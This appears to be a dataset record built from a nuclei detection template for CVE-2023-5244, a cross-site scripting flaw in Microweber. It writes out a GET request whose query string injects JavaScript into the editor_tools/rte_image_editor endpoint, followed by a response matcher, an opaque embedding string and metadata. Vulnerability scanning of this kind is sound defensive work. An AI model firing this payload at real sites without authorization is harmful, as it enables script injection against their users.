# Slot: 04ce63e67cbc3ceb
## Domain
security/nuclei/medium

## Invariant
Microweber < V.2.0 - Cross-Site Scripting

## Context
tags: cve, cve2023, huntr, xss, microweber, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2023/CVE-2023-5244.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/editor_tools/rte_image_editor?types=%27;});alert(document.domain);$(picker).on(%27Noodles%27,%20function(result)%20{%20var%20XSS=%27']

## Gate
- dsl part=body values=['status_code == 200', 'contains(content_type, "text/html")', 'contains_all(body, "alert(document.domain)", "microweber")'] cond=and

## Embedding
6fX++Rzw6gPzDRLwDwsG//UN/wEMBwnl7Q0A9P/J/u0OARYD/fj9CAcE8wnt7gP7/vcD7PYJA/gVBfgI/QvOGhcIBOjvB/wH+h0ACwjwAgfv/v8DAQX0DB4L+fEhA9oEIgL4fwME8vIfA+3mDgAG/xX1AfH8BwwC//EZ/BAKBhj5E/kJAgT+Av8LC/bv/fzwAQb/C/nxCCnm/PIPAP/6/gn2/B8D2PwOBfYC/wPr9vX6E/cP/f7rHQcB9QkHCfPx/f8SBQwEBeQyCvkE8P/88gn7+PcS/Ob49gwMBeIB6pT3/f7z+Qf3/AASF/ngAg4Q3e8PBvL0/A8ALQcD+wUNC94IAAIKCgj5Bf3nBfr1/gn3Ag8HFAP68wD49hfy6eQQBBDrIvoFGgoPAgf1//UJDPUJ/gQN8AcZBP385u0C/Kf3DBH08hLl8Qn+BwoNCRkU/gP9APQ9DwIG9hMGDvDuGP8OAffzFfz7Cvr+EeYC+QL9+gfs+wUNB/Dt/QgJ/Q/6

## Metadata
- source: marked
- severity: medium
